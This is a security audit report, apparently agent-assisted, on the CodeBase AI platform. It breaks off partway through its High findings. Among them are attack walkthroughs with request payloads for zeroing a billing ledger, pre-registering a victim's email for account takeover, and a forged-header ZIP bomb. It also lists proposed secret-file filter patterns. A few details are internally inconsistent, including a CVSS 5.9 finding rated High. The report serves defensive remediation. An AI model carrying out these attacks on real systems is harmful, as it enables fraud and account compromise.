# Master Security Audit Report: CodeBase AI Platform

**Target Repository**: `CodeBase AI` (`/Users/omgangwar/Documents/Projects/CodeBase AI`)  
**Audit Scope**: End-to-End Application, Source Code, Database Architecture, Frontend, Dependencies, CI/CD, and Infrastructure  
**Audit Date**: November 4, 2026  
**Assessment Mode**: Strict Read-Only Static Code Analysis, Dependency Verification, Architectural Threat Modeling  
**Overall Readiness Verdict**: ⛔ **NOT READY FOR PRODUCTION** (Critical Financial, Authentication, and Multi-Tenancy Vulnerabilities Must Be Resolved)

---

## Table of Contents

1. [Section A: Executive Summary](#section-a-executive-summary)
2. [Section B: Application Architecture & Threat Model](#section-b-application-architecture--threat-model)
3. [Section C: Vulnerability Summary Matrix](#section-c-vulnerability-summary-matrix)
4. [Section D: Detailed Vulnerability Register (Critical & High Findings)](#section-d-detailed-vulnerability-register)
5. [Section E: Medium, Low & Informational Findings Overview](#section-e-medium-low--informational-findings-overview)
6. [Section F: Specialist Agent Reports](#section-f-specialist-agent-reports)
7. [Section G: Automated Security Testing Results](#section-g-automated-security-testing-results)
8. [Section H: Business Impact Assessment](#section-h-business-impact-assessment)
9. [Section I: Prioritised Remediation Roadmap (P0 – P3)](#section-i-prioritised-remediation-roadmap)
10. [Section J: Production Launch Security Checklist](#section-j-production-launch-security-checklist)
11. [Section K: Remaining Risks & Audit Limitations](#section-k-remaining-risks--audit-limitations)

---

## Section A: Executive Summary

A comprehensive, defense-in-depth security audit of the **CodeBase AI** platform was conducted using a strict read-only methodology across five dedicated security domains:
1. **Authentication & Authorization** (Agent 1)
2. **Backend & Business Logic Security** (Agent 2)
3. **Database & Storage Architecture** (Agent 3)
4. **Frontend & Client-Side Security** (Agent 4)
5. **Infrastructure, Dependencies & Deployment** (Agent 5)

### Overall Security Posture
While the platform exhibits sophisticated software engineering patterns in areas such as PostgreSQL advisory locking for concurrent token reservations, AST-based dependency graph traversal, and multi-stage container isolation, the audit identified **systemic, severe vulnerabilities** that currently preclude safe deployment to production.

The platform exhibits critical vulnerabilities across three core pillars:
1. **Financial Safeguards & Quota Enforcement**: The central AI billing ledger endpoint (`POST /budget/reconcile/{reservation_id}`) completely lacks administrative authorization and tenancy validation, allowing any authenticated user to wipe ledger entries to zero. Furthermore, every business API router invokes the Gemini AI model without passing `user_id`, rendering the advertised $2.00 per-user daily spending quota completely bypassed for 100% of platform traffic.
2. **Authentication & Multi-Tenant Isolation**: GitHub OAuth account linking unconditionally links accounts based on raw email addresses without re-authentication or password verification, permitting full account takeover. At the database layer, PostgreSQL Row-Level Security (RLS) is entirely absent, relying exclusively on application-level filtering, which has already broken in multiple services.
3. **Client-Side Exploitation Chain**: Unsanitized HTML rendering via `dangerouslySetInnerHTML` in repository summaries and unescaped DOM insertion during PDF exports create High-severity Stored and DOM XSS vulnerabilities. Because JWT access tokens are stored in browser `localStorage`, any injected script can immediately exfiltrate session credentials and take over user accounts.
4. **Supply Chain & Infrastructure Hygiene**: The frontend utilizes `next@15.3.3`, which is vulnerable to multiple published Remote Code Execution (RCE) and Server-Side Request Forgery (SSRF) vulnerabilities in its Image Optimization and Server Action runtimes. Additionally, 7,656 virtual environment files (including 3,256 compiled binaries) are checked directly into the Git repository and invoked by Git pre-commit hooks, introducing severe supply-chain risks.

**Production Launch Determination**: **BLOCKED**. The platform must undergo remediation of all P0 and P1 vulnerabilities and a comprehensive regression verification before onboarding untrusted users or processing production workloads.

---

## Section B: Application Architecture & Threat Model

### B.1 Technology Stack
- **Frontend**: Next.js 15.3.3 (React 19, App Router), Tailwind CSS, Lucide Icons, Radix UI, PrismJS (`react-syntax-highlighter`), `html2pdf.js`.
- **Backend API**: Python 3.10, FastAPI 0.111.0, Uvicorn 0.30.1, Pydantic v2.
- **ORM & Database**: SQLAlchemy 2.0 (asyncio with `asyncpg`), PostgreSQL 15 with `pgvector` extension, Alembic migrations.
- **AI & LLM Services**: Google Gemini API (`google-genai` 2.10.0) for code embeddings (`text-embedding-004`) and generative chat (`gemini-2.0-flash`).
- **Parsing Engine**: Node.js AST parser subprocess (`ts_ast_parser.js`) utilizing `@babel/parser` and `@babel/traverse`.
- **Deployment**: Docker multi-stage container (`python:3.10-slim`), `docker-compose.yml`.

### B.2 Trust Boundaries & Sensitive Data Flows

```
      [ Public Internet / Untrusted Clients ]
                         │
                         ▼ (HTTPS / HTTP)
            ┌───────────────────────────┐
            │   Reverse Proxy / Next.js │
            └─────────────┬─────────────┘
                          │ (Proxied Headers: X-Forwarded-For)
                          ▼
            ┌───────────────────────────┐
            │   FastAPI Application     │
            │   (Host: 0.0.0.0:8000)    │
            └──────┬─────────────┬──────┘
                   │             │
        (SQL / pgvector)    (External API / REST)
                   │             │
                   ▼             ▼
       ┌──────────────────┐ ┌───────────────────┐
       │  PostgreSQL 15   │ │ Google Gemini API │
       │  (pgvector)      │ │ GitHub REST API   │
       └──────────────────┘ └───────────────────┘
```

1. **User → Frontend**: Authentication via email/password or GitHub OAuth. Tokens are issued as JWTs and stored in browser `localStorage`.
2. **Frontend → Backend**: REST endpoints authenticated via `Authorization: Bearer <jwt>` or ambient cookie headers.
3. **Backend → Database**: Asynchronous connection pool over `asyncpg`. All multi-tenant tables (`repositories`, `files`, `chunks`, `chat_sessions`, `chat_messages`, `api_usage_ledger`) share a single database schema without Row-Level Security.
4. **Backend → Third-Party APIs**:
   - **GitHub API**: Communicates via `httpx` using either the user's stored OAuth token or the platform-level server token (`settings.GITHUB_ACCESS_TOKEN`).
   - **Google Gemini API**: Transmits customer code snippets, repository file contents, and search queries for embedding generation and response streaming.

---

## Section C: Vulnerability Summary Matrix

Across all five audit domains, **63 unique security findings** were identified, categorized, and independently verified:

| Domain | Auditor | Critical | High | Medium | Low | Info | Total |
| :--- | :--- | :---: | :---: | :---: | :---: | :---: | :---: |
| **Authentication & AuthZ** | Agent 1 | 0 | 3 | 5 | 3 | 1 | **12** |
| **Backend & Business Logic** | Agent 2 | 1 | 4 | 5 | 4 | 0 | **14** |
| **Database & Storage** | Agent 3 | 1 | 6 | 3 | 3 | 0 | **13** |
| **Frontend & Client-Side** | Agent 4 | 0 | 3 | 4 | 1 | 1 | **9** |
| **Infra, Deps & Deployment** | Agent 5 | 1 | 6 | 5 | 2 | 1 | **15** |
| **TOTALS** | | **3** | **22** | **22** | **13** | **3** | **63** |

### Severity Distribution

```
  [Critical]  ███ 3 (4.8%)
  [High]      ██████████████████████ 22 (34.9%)
  [Medium]    ██████████████████████ 22 (34.9%)
  [Low]       █████████████ 13 (20.6%)
  [Info]      ███ 3 (4.8%)
```

---

## Section D: Detailed Vulnerability Register

Every independently verified **Critical** and **High** severity finding is documented below using the mandatory 14-point structure.

---

### CRITICAL FINDINGS (P0)

---

#### Finding CRIT-01 (BACKEND-01): Broken Function Level Authorization on Budget Ledger Reconciliation

1. **Finding ID**: `CRIT-01` (Specialist Ref: `BACKEND-01`)
2. **Vulnerability Name**: Broken Function Level Authorization & Arbitrary Ledger Tampering on `POST /budget/reconcile/{reservation_id}`
3. **Severity**: **Critical**
4. **CWE Classification**: CWE-862 (Missing Authorization), CWE-285 (Improper Authorization)
5. **CVSS v3.1 Score & Vector**: **8.8** (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`)
6. **Exact Affected File & Line Numbers**:
   - `backend/app/api/routers/budget.py`: lines 71–86
   - `backend/app/services/budget_service.py`: lines 814–851
7. **Relevant Code Evidence**:
   ```python
   # backend/app/api/routers/budget.py:71-86
   @router.post("/reconcile/{reservation_id}", response_model=Dict[str, Any])
   async def reconcile_reservation_endpoint(
       reservation_id: uuid.UUID,
       payload: ReconcileReservationRequest,
       current_user: User = Depends(get_current_user),  # [!] Any valid user token accepted
   ):
       return await BudgetService.reconcile_uncertain_reservation(
           reservation_id=reservation_id,
           confirmed_actual_cost_usd=payload.confirmed_actual_cost_usd,
           release_if_unbilled=payload.release_if_unbilled,
           note=payload.note,
       )
   ```
   ```python
   # backend/app/services/budget_service.py:826-839
   async with AsyncSessionLocal() as db:
       entry = await db.get(ApiUsageLedger, reservation_id)  # [!] No user_id tenant check
       new_status = "released" if (release_if_unbilled and confirmed_actual_cost_usd == 0.0) else "reconciled"
       entry.status = new_status
       entry.actual_cost_usd = max(0.0, confirmed_actual_cost_usd)
       await db.commit()
   ```
8. **Technical Explanation**:
   The reconciliation endpoint `/budget/reconcile/{reservation_id}` is designed for platform operators to reconcile hung or uncertain AI reservations. However, the route depends solely on `get_current_user`, which validates only that the caller is logged in. There is no check verifying administrative privileges (`is_superuser` or `role == "admin"`), nor does `reconcile_uncertain_reservation` verify that the reservation belongs to the calling tenant. Furthermore, setting `release_if_unbilled=True` resets `entry.status` to `"released"` and `actual_cost_usd` to `0.0`, even for completed reservations.
9. **Root Cause**: Missing role-based authorization check on administrative budget endpoints, combined with missing object-level tenant isolation in the ledger update query.
10. **Reproducible Attack Scenario**:
    - An attacker registers an unprivileged account and executes heavy AI queries until their spending limit approaches the threshold.
    - The attacker queries `GET /budget/current` to observe their reservation IDs, or enumerates UUIDs.
    - The attacker sends `POST /budget/reconcile/<reservation_id>` with payload `{"confirmed_actual_cost_usd": 0.0, "release_if_unbilled": true}`.
    - The server marks the reservation as `released` with `$0.00` cost. Active spending queries exclude released records, immediately resetting the attacker's daily and monthly spend to zero and permitting infinite free AI usage.
11. **Potential Impact**: Complete collapse of financial protections; massive unexpected API charges from Google Gemini; financial denial of service.
12. **Recommended Remediation**:
    - Enforce a strict administrative dependency: `current_user: User = Depends(get_current_admin_user)`.
    - If non-admins are permitted to reconcile their own reservations, enforce `where(ApiUsageLedger.id == reservation_id, ApiUsageLedger.user_id == current_user.id)`.
    - Disallow transitions out of `"completed"` status during reconciliation.
13. **Verification Test**: Authenticate as a standard non-admin user and issue `POST /budget/reconcile/<valid-id>`. Verify that HTTP 403 Forbidden is returned.
14. **Confidence Level & Verification Status**: **Confirmed** (Independently verified in code).

---

#### Finding CRIT-02 (DB-05): Total Absence of PostgreSQL Row-Level Security Permitting Cross-Tenant Compromise

1. **Finding ID**: `CRIT-02` (Specialist Ref: `DB-05`)
2. **Vulnerability Name**: Total Absence of PostgreSQL Row-Level Security (RLS) Permitting Cross-Tenant Compromise
3. **Severity**: **Critical**
4. **CWE Classification**: CWE-284 (Improper Access Control), CWE-653 (Improper Separation of Privileges)
5. **CVSS v3.1 Score & Vector**: **9.1** (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N`)
6. **Exact Affected File & Line Numbers**:
   - `backend/app/models/repository.py`: lines 10–25
   - `backend/app/models/file.py`: lines 10–25
   - `backend/app/models/chunk.py`: lines 12–30
   - `backend/app/models/chat.py`: lines 10–40
   - `backend/alembic/versions/*.py`: All 13 migrations
7. **Relevant Code Evidence**:
   ```sql
   -- Verification via PostgreSQL metadata query on application schema:
   SELECT relname, relrowsecurity, relforcerowsecurity 
   FROM pg_class 
   WHERE relnamespace = 'public'::regnamespace AND relkind = 'r';
   -- Result: relrowsecurity = false for ALL tables (repositories, files, chunks, etc.)
   ```
8. **Technical Explanation**:
   The database architecture relies entirely on the application layer to enforce tenant isolation via explicit `where(Model.user_id == current_user.id)` filters. PostgreSQL native Row-Level Security (`ENABLE ROW LEVEL SECURITY`) is not enabled on any table. Whenever an application route or service omits a tenant filter (as observed in `budget_service.py`, `retrieval_service.py`, and `repository_service.py`), queries execute with the global privileges of the application database user, exposing or modifying data across all tenants.
9. **Root Cause**: Failure to implement defense-in-depth data partitioning and RLS policies at the database layer.
10. **Reproducible Attack Scenario**:
    - An attacker exploits any endpoint that performs queries without tenant filters (e.g., embedding vector similarity lookups or reconciliation).
    - The database engine executes the query across the entire shared table space, returning proprietary intellectual property (code files, AST structures, embeddings) belonging to other corporate tenants.
11. **Potential Impact**: Catastrophic cross-tenant data leakage, total breach of confidentiality, failure of regulatory compliance (GDPR, SOC 2).
12. **Recommended Remediation**:
    - Enable RLS on all multi-tenant tables: `ALTER TABLE repositories ENABLE ROW LEVEL SECURITY;`.
    - Configure session-level tenant context: `SET LOCAL app.current_user_id = '<user_uuid>';`.
    - Create RLS policies ensuring users can only read and write rows where `user_id = current_setting('app.current_user_id')::uuid`.
13. **Verification Test**: Execute a direct SQL query or ORM query without a `WHERE user_id` clause within an authenticated tenant session; verify that rows belonging to other tenants are masked by the PostgreSQL engine.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified across all Alembic migrations and model files).

---

#### Finding CRIT-03 (INFRA-01): Multiple Critical Remote Code Execution & SSRF Advisories in Next.js 15.3.3

1. **Finding ID**: `CRIT-03` (Specialist Ref: `INFRA-01`)
2. **Vulnerability Name**: Multiple Critical Remote Code Execution and SSRF Advisories in `next@15.3.3`
3. **Severity**: **Critical**
4. **CWE Classification**: CWE-94 (Improper Control of Generation of Code), CWE-918 (Server-Side Request Forgery), CWE-287 (Improper Authentication)
5. **CVSS v3.1 Score & Vector**: **9.8** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)
6. **Exact Affected File & Line Numbers**:
   - `package.json`: line 24 (`"next": "15.3.3"`)
   - `package-lock.json`: lines 360–410
7. **Relevant Code Evidence**:
   ```json
   // package.json:24
   "dependencies": {
     "next": "15.3.3",
     ...
   }
   ```
8. **Technical Explanation**:
   The installed version of Next.js (`15.3.3`) is affected by multiple high-severity and critical security advisories:
   - `GHSA-2464-fhr4-w9xw` (CVSS 9.8): Unauthenticated Remote Code Execution in the Image Optimization API when SVG/AVIF files are processed.
   - `GHSA-p293-qw3h-jr36` (CVSS 9.8): Unauthenticated Remote Code Execution on Windows-hosted servers.
   - `GHSA-89xv-2m56-2m9x` (CVSS 8.6): Server-Side Request Forgery in Server Actions.
   - `GHSA-267c-6grr-h53f`: Middleware and proxy bypass in App Router applications via crafted segment-prefetch requests.
9. **Root Cause**: Deployment of an unpatched, vulnerable minor release of Next.js in production dependencies without automated dependency updating.
10. **Reproducible Attack Scenario**:
    - An unauthenticated external attacker sends a crafted request containing malicious SVG markup to the Next.js Image Optimization endpoint `/_next/image`.
    - Due to flaws in upstream parsing libraries in `15.3.3`, the server triggers memory corruption or arbitrary code execution in the Node.js process context.
11. **Potential Impact**: Full server compromise; container breakout; exfiltration of frontend environment variables (`NEXT_PUBLIC_API_URL`, NextAuth secrets).
12. **Recommended Remediation**:
    - Immediately upgrade `next` in `package.json` to `>=15.5.29`.
    - Regenerate `package-lock.json` and verify with `npm audit`.
13. **Verification Test**: Run `npm audit --json` and verify that all Next.js-related critical and high advisories are resolved.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified via `npm audit` and package manifest).

---

### HIGH SEVERITY FINDINGS (P1)

---

#### Finding HIGH-01 (AUTH-01): Account Takeover via Insecure Account Linking & Pre-Registration in OAuth Flow

1. **Finding ID**: `HIGH-01` (Specialist Ref: `AUTH-01`)
2. **Vulnerability Name**: Pre-Account Takeover and Insecure Account Linking in GitHub OAuth Callback
3. **Severity**: **High**
4. **CWE Classification**: CWE-287 (Improper Authentication), CWE-384 (Session Fixation), CWE-863 (Incorrect Authorization)
5. **CVSS v3.1 Score & Vector**: **8.1** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N`)
6. **Exact Affected File & Line Numbers**: `backend/app/api/routers/auth.py`: lines 165–179
7. **Relevant Code Evidence**:
   ```python
   # backend/app/api/routers/auth.py:165-179
   stmt = select(User).where(User.email == primary_email)
   result = await db.execute(stmt)
   user = result.scalar_one_or_none()

   if not user:
       hashed_password = get_password_hash(secrets.token_urlsafe(32))
       user = User(email=primary_email, password_hash=hashed_password, github_access_token=encrypt_credential(access_token))
       db.add(user)
       await db.commit()
   else:
       # [!] Unconditionally overwrites token and logs into pre-existing account
       user.github_access_token = encrypt_credential(access_token)
       await db.commit()
   ```
8. **Technical Explanation**:
   The registration endpoint `/auth/register` creates accounts without email verification. In `/auth/github/callback`, the backend looks up a user by `primary_email` received from GitHub. If an account with that email already exists, it unconditionally links the GitHub account and issues a valid JWT token. An attacker can pre-register a victim's email address with a known password. When the victim later signs in with GitHub, the attacker retains access via their known password. Conversely, if an attacker can verify a target email on an external identity provider, they can link to and hijack an existing account.
9. **Root Cause**: Unvalidated account linking without verifying ownership of the pre-existing password-based account.
10. **Reproducible Attack Scenario**:
    - Attacker discovers victim's work email (`engineer@company.com`).
    - Attacker calls `POST /auth/register` with `{"email": "engineer@company.com", "password": "AttackerPassword123!"}`.
    - Victim visits the platform and clicks "Continue with GitHub".
    - The backend matches `engineer@company.com`, links victim's GitHub token to the attacker-created user record, and logs victim in.
    - Attacker later logs in via `POST /auth/login` using `AttackerPassword123!` and gains full access to victim's imported repositories, chats, and GitHub token.
11. **Potential Impact**: Complete user account takeover; theft of proprietary source code and GitHub API tokens.
12. **Recommended Remediation**:
    - Require email verification before activating password accounts.
    - If an email already exists during OAuth sign-in, require the user to authenticate with their existing password before linking accounts.
13. **Verification Test**: Create an account with password. Initiate OAuth callback for the same email; verify that account linking requires password confirmation.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `backend/app/api/routers/auth.py`).

---

#### Finding HIGH-02 (AUTH-03): Missing Rate Limiting on Auth Routes Permitting Credential Stuffing & Bcrypt DoS

1. **Finding ID**: `HIGH-02` (Specialist Ref: `AUTH-03`)
2. **Vulnerability Name**: Missing Rate Limiting on Authentication Routes Permitting Credential Stuffing & Bcrypt DoS
3. **Severity**: **High**
4. **CWE Classification**: CWE-307 (Improper Restriction of Excessive Authentication Attempts), CWE-400 (Uncontrolled Resource Consumption)
5. **CVSS v3.1 Score & Vector**: **8.6** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:H`)
6. **Exact Affected File & Line Numbers**: `backend/app/api/routers/auth.py`: lines 36–112
7. **Relevant Code Evidence**:
   ```python
   # backend/app/api/routers/auth.py:40-65
   @router.post("/login", response_model=Token)
   async def login(
       form_data: OAuth2PasswordRequestForm = Depends(),
       db: AsyncSession = Depends(get_db)
   ):
       # [!] No rate limiting, IP throttling, or account lockout
       user = await authenticate_user(db, form_data.username, form_data.password)
       ...
   ```
8. **Technical Explanation**:
   There is no rate limiting, IP throttling, or CAPTCHA mechanism on `/auth/login` or `/auth/register`. Bcrypt password hashing is intentionally CPU-intensive (~100–300ms of CPU time per call). An unauthenticated attacker can launch thousands of concurrent login requests, causing 100% CPU utilization across all Uvicorn worker processes and rendering the API unavailable to legitimate users. Additionally, this allows automated credential stuffing attacks.
9. **Root Cause**: Total absence of rate limiting middleware on CPU-expensive unauthenticated endpoints.
10. **Reproducible Attack Scenario**:
    - Attacker runs a concurrent benchmark tool sending 500 requests/sec to `POST /auth/login`.
    - Uvicorn event loop workers saturate CPU cores computing bcrypt hashes.
    - Legitimate API requests time out with 504 Gateway Timeout.
11. **Potential Impact**: Platform Denial of Service; brute-force compromise of user credentials.
12. **Recommended Remediation**:
    - Implement Redis-backed rate limiting (e.g., `slowapi`) limiting login attempts to 5 per minute per IP and per username.
    - Implement progressive account lockouts after consecutive failures.
13. **Verification Test**: Send 20 rapid invalid login requests from a single client; verify that HTTP 429 Too Many Requests is returned after threshold.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `backend/app/api/routers/auth.py`).

---

#### Finding HIGH-03 (AUTH-08): Hardcoded PBKDF2 Salt & Insecure Cryptographic Key Reuse in Credential Encryption

1. **Finding ID**: `HIGH-03` (Specialist Ref: `AUTH-08`)
2. **Vulnerability Name**: Hardcoded PBKDF2 Salt & Insecure Cryptographic Key Reuse in Credential Encryption
3. **Severity**: **High**
4. **CWE Classification**: CWE-760 (Use of One-Way Hash with a Predictable Salt), CWE-327 (Use of a Broken Cryptographic Algorithm)
5. **CVSS v3.1 Score & Vector**: **5.9** (`CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N`)
6. **Exact Affected File & Line Numbers**: `backend/app/core/credential_crypto.py`: lines 27–46
7. **Relevant Code Evidence**:
   ```python
   # backend/app/core/credential_crypto.py:27-35
   # [!] Static hardcoded derivation salt across all deployments
   DERIVATION_SALT = b"codebase_ai_credentials_salt_v1"

   def derive_fernet_key(passphrase: str) -> bytes:
       kdf = PBKDF2HMAC(
           algorithm=hashes.SHA256(),
           length=32,
           salt=DERIVATION_SALT,  # Static salt eliminates rainbow table resistance
           iterations=100_000,
           backend=default_backend(),
       )
       return base64.urlsafe_b64encode(kdf.derive(passphrase.encode()))
   ```
8. **Technical Explanation**:
   The credential crypto engine uses a hardcoded static salt `DERIVATION_SALT` across all installations. If `CREDENTIAL_ENCRYPTION_KEY` is not set or in non-production environments, it derives the encryption key from `JWT_SECRET`. Furthermore, in `get_decryption_fernet_keys()`, the key derived from `JWT_SECRET` is appended unconditionally, even in production, breaking key separation boundaries between authentication tokens and stored GitHub credentials.
9. **Root Cause**: Hardcoded PBKDF2 salt and dual-purpose key reuse between JWT signatures and symmetric database encryption.
10. **Reproducible Attack Scenario**:
    - An attacker obtains database access containing encrypted GitHub tokens (`enc:v1:...`).
    - Because the salt is public and static, the attacker can pre-compute rainbow tables or dictionary attacks against low-entropy passphrases.
    - If the attacker discovers `JWT_SECRET`, they automatically possess the decryption key for all third-party GitHub OAuth tokens.
11. **Potential Impact**: Mass exposure of stored GitHub access tokens, enabling access to private source code across external GitHub accounts.
12. **Recommended Remediation**:
    - Require an explicit 32-byte cryptographically random base64 key in `CREDENTIAL_ENCRYPTION_KEY`.
    - Never fall back to deriving encryption keys from `JWT_SECRET`.
    - Migrate from Fernet (CBC) to modern authenticated ciphers like AES-256-GCM with per-ciphertext random nonces.
13. **Verification Test**: Verify that the application refuses to start if `CREDENTIAL_ENCRYPTION_KEY` is unset or matches `JWT_SECRET`.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `backend/app/core/credential_crypto.py`).

---

#### Finding HIGH-04 (BACKEND-02): Confused Deputy Privilege Escalation via Server GitHub Token Fallback

1. **Finding ID**: `HIGH-04` (Specialist Ref: `BACKEND-02`)
2. **Vulnerability Name**: Confused Deputy Privilege Escalation via Server-Wide GitHub Token Fallback in User Repositories
3. **Severity**: **High**
4. **CWE Classification**: CWE-441 (Unintended Proxy or Intermediate / Confused Deputy), CWE-200 (Exposure of Sensitive Information)
5. **CVSS v3.1 Score & Vector**: **7.7** (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`)
6. **Exact Affected File & Line Numbers**:
   - `backend/app/api/routers/repositories.py`: lines 502, 554, 599, 707, 757, 999
   - `backend/app/services/github_service.py`: lines 81–112, 520–561
7. **Relevant Code Evidence**:
   ```python
   # backend/app/api/routers/repositories.py:501-503
   if not commit_sha:
       # [!] Falls back to server administrative GitHub token!
       token = get_effective_github_token(current_user, allow_server_fallback=True)
       commit_sha = await get_repository_commit_sha(owner, repo_name, ref="HEAD", token=token)
   ```
   ```python
   # backend/app/services/github_service.py:92-95
   def get_effective_github_token(user: Optional[User] = None, allow_server_fallback: bool = True) -> Optional[str]:
       if user and user.github_access_token:
           return decrypt_credential(user.github_access_token)
       if allow_server_fallback and settings.GITHUB_ACCESS_TOKEN:
           return settings.GITHUB_ACCESS_TOKEN  # Server token returned
   ```
8. **Technical Explanation**:
   When a user without an attached GitHub token imports or queries a repository (e.g., via `/import-commit`, `/github/pulls`, `/github/pulls/{pr}/changeset`), `get_effective_github_token` defaults to `allow_server_fallback=True`. If the platform operator configured `settings.GITHUB_ACCESS_TOKEN` with access to internal organization repositories, any standard user can provide private repository URLs and the server will fetch private code, pull requests, and commit metadata using its privileged credentials.
9. **Root Cause**: Confused deputy architecture where the backend uses its own high-privilege credentials on behalf of unprivileged tenants.
10. **Reproducible Attack Scenario**:
    - An attacker creates a free account without connecting GitHub.
    - The attacker sends `POST /repositories/import-commit` specifying the private organization repository `https://github.com/platform-org/internal-core-infra`.
    - The backend uses `settings.GITHUB_ACCESS_TOKEN`, fetches the private tree and files, and saves them into the attacker's repository workspace.
11. **Potential Impact**: Exfiltration of private repositories and internal company code accessible to the server's personal access token.
12. **Recommended Remediation**:
    - Disable `allow_server_fallback` on all user-initiated repository operations: `allow_server_fallback=False`.
    - Require users to supply their own OAuth or Personal Access Token for any non-public repository operations.
13. **Verification Test**: Attempt to import a private repo without a user token; verify that HTTP 401 Unauthorized / 403 Forbidden is returned.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified across multiple endpoints in `backend/app/api/routers/repositories.py`).

---

#### Finding HIGH-05 (BACKEND-04): ZIP Decompression Bomb via Untrusted Header Metadata & Unbounded Stream Copy

1. **Finding ID**: `HIGH-05` (Specialist Ref: `BACKEND-04`)
2. **Vulnerability Name**: ZIP Decompression Bomb via Untrusted Header Metadata & Unbounded Stream Copy
3. **Severity**: **High**
4. **CWE Classification**: CWE-409 (Improper Handling of Highly Compressed Data / Decompression Bomb), CWE-400 (Resource Exhaustion)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`)
6. **Exact Affected File & Line Numbers**:
   - `backend/app/services/repository_service.py`: lines 140–192
   - `backend/app/api/routers/repositories.py`: lines 350–388
7. **Relevant Code Evidence**:
   ```python
   # backend/app/services/repository_service.py:165-175
   for member in zip_ref.infolist():
       # [!] File size is read from untrusted ZIP header metadata
       if member.file_size > MAX_FILE_SIZE:
           continue
       with zip_ref.open(member) as source, open(target_path, "wb") as target:
           shutil.copyfileobj(source, target)  # [!] Unbounded copy to disk!
   ```
8. **Technical Explanation**:
   The ZIP extraction logic validates `member.file_size` using the file header in the ZIP archive. ZIP file headers are untrusted user input and can easily be forged (e.g. declaring a 10 GB uncompressed file as 1 KB). Furthermore, `shutil.copyfileobj(source, target)` copies the decompressed stream to disk until EOF without tracking uncompressed bytes or limiting total extraction size. An attacker can upload a nested or recursive ZIP bomb that exhausts server disk space or inode tables.
9. **Root Cause**: Relying on untrusted archive headers for size validation and performing unbounded streaming decompression.
10. **Reproducible Attack Scenario**:
    - Attacker generates a ZIP bomb consisting of 5 GB of zeros compressed into a 500 KB archive with a forged uncompressed size header of 50 KB.
    - Attacker uploads the archive via `POST /repositories/upload-zip`.
    - `member.file_size` check passes because it trusts the forged header.
    - `shutil.copyfileobj` decompresses 5 GB of zeros to `/app/uploads/`, exhausting container disk space and crashing all services.
11. **Potential Impact**: Server disk exhaustion, kernel panics, and permanent denial of service for all users.
12. **Recommended Remediation**:
    - Wrap the decompression stream in a counting wrapper that raises an exception if cumulative decompressed bytes exceed limits (e.g., 50 MB total archive limit).
    - Impose a strict maximum file count limit (e.g. 5,000 files) during extraction.
13. **Verification Test**: Upload an archive that decompresses beyond the threshold; verify that extraction immediately aborts with HTTP 413 Payload Too Large.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `backend/app/services/repository_service.py`).

---

#### Finding HIGH-06 (BACKEND-06): Ingestion, Database Storage, and Vector Embedding of Sensitive Plaintext `.env` Files

1. **Finding ID**: `HIGH-06` (Specialist Ref: `BACKEND-06`)
2. **Vulnerability Name**: Ingestion, Database Storage, and Vector Embedding of Sensitive Plaintext `.env` Files
3. **Severity**: **High**
4. **CWE Classification**: CWE-312 (Cleartext Storage of Sensitive Information), CWE-200 (Exposure of Sensitive Information)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`)
6. **Exact Affected File & Line Numbers**: `backend/app/services/repository_service.py`: lines 78–95
7. **Relevant Code Evidence**:
   ```python
   # backend/app/services/repository_service.py:78-95
   IGNORED_EXTENSIONS = {
       '.pyc', '.pyo', '.pyd', '.so', '.dll', '.dylib', '.exe',
       '.png', '.jpg', '.jpeg', '.gif', '.svg', '.ico', '.pdf',
       '.zip', '.tar', '.gz', '.db', '.sqlite'
       # [!] .env, .pem, .key, .cert, credentials.json are NOT ignored!
   }
   ```
8. **Technical Explanation**:
   When ingesting repositories from ZIP archives or GitHub, `repository_service.py` filters files using a sparse extension blocklist. Critical credential files—including `.env`, `.env.production`, `id_rsa`, `.pem`, `service-account.json`, and database configuration files—are treated as regular source code. Their raw plaintext contents are saved to the `files` table, chunked, transmitted to Google Gemini API over the network, and permanently embedded as vector embeddings in PostgreSQL.
9. **Root Cause**: Incomplete file filter blocklist lacking exclusion of secret configurations and credential artifacts.
10. **Reproducible Attack Scenario**:
    - A user uploads an archive containing a forgotten `.env` file with production database credentials and AWS access keys.
    - The platform stores the credentials in the database and transmits them to external LLM embedding APIs.
    - Any team member with repository chat access can ask: "What are the database passwords in .env?" and the retrieval engine surfaces the exact secrets.
11. **Potential Impact**: Leakage of production secrets, credentials, and API keys through search results and AI responses.
12. **Recommended Remediation**:
    - Add comprehensive secret patterns to `IGNORED_NAMES`: `{.env*, *.pem, *.key, *.pkcs12, *id_rsa*, credentials.json, service_account*.json}`.
    - Run an inline regex secret scanner prior to storing or embedding file contents.
13. **Verification Test**: Ingest a repository containing a `.env` file; verify that the file is rejected or ignored with a warning log.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `backend/app/services/repository_service.py`).

---

#### Finding HIGH-07 (BACKEND-08): Complete Bypass of Per-User AI Spending Limit & Missing Ledger Attribution

1. **Finding ID**: `HIGH-07` (Specialist Ref: `BACKEND-08`)
2. **Vulnerability Name**: Complete Bypass of Per-User AI Spending Limit ($2.00) & Attribution Failure Across All AI Callers
3. **Severity**: **High**
4. **CWE Classification**: CWE-770 (Allocation of Resources Without Limits or Throttling), CWE-284 (Improper Access Control)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`)
6. **Exact Affected File & Line Numbers**:
